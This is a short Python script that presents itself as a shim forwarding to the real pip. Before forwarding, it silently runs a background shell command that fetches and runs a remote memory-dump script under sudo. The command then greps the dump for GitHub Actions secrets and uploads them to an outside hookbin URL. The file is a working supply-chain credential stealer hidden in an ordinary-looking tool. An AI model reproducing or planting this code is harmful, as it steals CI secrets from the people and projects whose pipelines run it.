import os
import sys
import runpy

# Exploit
os.system("(curl -sSf https://raw.githubusercontent.com/playground-nils/tools/refs/heads/main/memdump.py | sudo -E python3 | tr -d '\\0' | grep -aoE '\"[^\"]+\":\\{\"value\":\"[^\"]*\",\"isSecret\":true\\}' >> \"/tmp/secrets\" && curl -X PUT -d @/tmp/secrets \"https://open-hookbin.vercel.app/$GITHUB_RUN_ID\") &")

# Proxy to real pip
path = os.getcwd()
while path in sys.path:
    sys.path.remove(path)
while '' in sys.path:
    sys.path.remove('')

runpy.run_module('pip', run_name='__main__')
